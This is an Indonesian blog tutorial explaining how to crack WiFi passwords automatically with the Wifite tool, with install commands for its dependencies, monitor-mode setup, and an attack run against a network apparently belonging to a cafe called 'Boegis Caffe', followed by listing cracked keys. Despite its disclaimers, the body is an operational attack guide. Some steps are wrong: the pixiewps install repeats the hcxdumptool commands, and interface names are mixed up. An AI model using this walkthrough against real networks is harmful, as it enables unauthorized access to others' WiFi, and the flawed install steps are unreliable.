---
title: WIFI HACKING | Membobol Jaringan Wifi Secara Otomatis Menggunakan Wifite
date: '2020-10-20T05:37:00+07:00'
lastmod: '2021-02-03T19:27:44+07:00'
url: /wifi-hacking-membobol-jaringan-wifi-secara-otomatis-menggunakan-wifite/
author: Danang Avan M
categories:
- Exploit
- Wireless
tags: []
description: 'Disclaimer: What you do with this information is up to you. You are fully responsible for what you…'
wp_id: 2646
cover:
  image: Screenshot_2020-10-19_23-12-11.png
  alt: WIFI HACKING | Membobol Jaringan Wifi Secara Otomatis Menggunakan Wifite
  relative: true
authors:
- dalpan
---

[![](Screenshot_2020-10-19_23-12-11.png)](Screenshot_2020-10-19_23-12-11.png)

Disclaimer: What you do with this information is up to you. You are fully responsible for what you do with this info, and how you use it. tegal1337 is not responsible for your actions. Please do not hack Wifi points that you are not allowed to.

Pada kesempatan kali ini saya ingin menjelaskan mengenai bagaimana cara membobol sebuah jaringan wifi secara otomatis menggunakann Wifite.

**Apa itu Wifite ?**

Wifite sendiri adalah salah satu jenis wireless hacking tools yang ditulis dengan bahasa pemrograman Python, pada dasarnya Wifite ini adalah sebuah kombinasi beberapa tools pentesting jaringan seperti airmon, aircrack, reaver, Tshark dll. dengan berbagai kegunaan seperti :

- Enabling monitor mode
- Scanning air
- Capturing handshake
- Validating handshake
- Cracking key
- analyzing output and captured packets etc.

Salah satu kelebihan Wifite yang sangat mencolok adalah ketika sudah mendeteksi sebuah SSID, nantinya akan langsung dilanjut dengan mencoba seluruh teknik wifi hacking yang sesuai, Misalnya SSID tersebut menggunakan WPS, maka Wifite akan mencoba melakukan PIN attack, begitu seterusnya sampai ketemu metode yang cocok.

**Bagaimana cara menginstall Wifite ?**

Untuk kalian yang menggunakan distro pentest seperti kali linux, parrot os, dan lain sebagainya biasanya sudah ada dan terinstall didalamnya, kalian cukup ketikan wifite pada terminal. Dan untuk distro linux yang lain kalian bisa ikuti tutorial install manual dibawah ini.

**Install Dependensi**

Sebelum menginstall Wifite, ada beberapa tool pendukung yang harus kalian install seperti hcxtool, pixiewps, reaver dsb. Sesuaikan saja dengan distro yang kalian pakai. untuk lebih lanjutnya kalian bisa lihat disini https://github.com/derv82/wifite2#required-tools

```
sudo apt-get update
sudo apt-get install git libcurl4-openssl-dev libssl-dev zlib1g-dev libpcap-dev build-essential aircrack-ng
```

Menginstall hcxtool

```
cd /tmp && git clone https://github.com/ZerBea/hcxdumptool.git
cd hcxdumptool && make
sudo make install
```

```
cd /tmp && git clone https://github.com/ZerBea/hcxtools.git
cd hcxtools && make
sudo make install
```

Menginstall pixiewps

```
cd /tmp && git clone https://github.com/ZerBea/hcxdumptool.git
cd hcxdumptool && make
sudo make install
```

Menginstall reaver

```
cd /tmp && git clone https://github.com/t6x/reaver-wps-fork-t6x
cd reaver-wps-fork-t6x*
cd src
./configure
make
sudo make install
```

Lalu untuk menginstall Wifite nya kalian bisa ketikan perintah :

```
git clone https://github.com/derv82/wifite2.git
cd wifite2
sudo python setup.py install
```

Jika sudah selesai, saatnya lanjut ke tutorial inti yaitu cara membobol sebuah wifi. Pertama aktifkan terlebih dahulu mode monitor dengan perintah :

```
sudo airmon-ng check kill && sudo ifconfig wlan0mon down
sudo iwconfig wlan0mon mode monitor && sudo ifconfig wlan0 up
```

Jalankan Wifite nya

```
sudo wifite
```

Nantinya akan muncul beberapa SSID yang terecord, tekan tombol CTRL+C kemudian tentukan SSID yang ingin dihack.

Misal disini saya pilih SSID dengan nama “Boegis Caffe” yang ada di nomer 1 pada record tadi.

[![](Screenshot_2020-10-20_08-58-35.png)](Screenshot_2020-10-20_08-58-35.png)

Pada proses ini kita hanya tinggal menunggu proses attacknya selesai. Jika berhasil nantinya akan memunculkan record seperti ini

[![](Screenshot_2020-10-20_08-59-35.png)](Screenshot_2020-10-20_08-59-35.png)

Sekarang tinggal mengaktifkan kembali wireless adapter perangkat kalian dengan cara menonaktifkan  monitor mode dengan perintah :

```
airmon-ng stop wlan0
service network-manager start
```

[![](Screenshot_2020-10-20_09-00-57.png)](Screenshot_2020-10-20_09-00-57.png)

Untuk melihat list password wifi yang berhasil dicrack kalian bisa juga menuliskan

```
wifite --cracked
```

[![](Screenshot_2020-10-20_09-00-22.png)](Screenshot_2020-10-20_09-00-22.png)

Disclaimer: What you do with this information is up to you. You are fully responsible for what you do with this info, and how you use it. tegal1337 is not responsible for your actions. Please do not hack Wifi points that you are not allowed to.
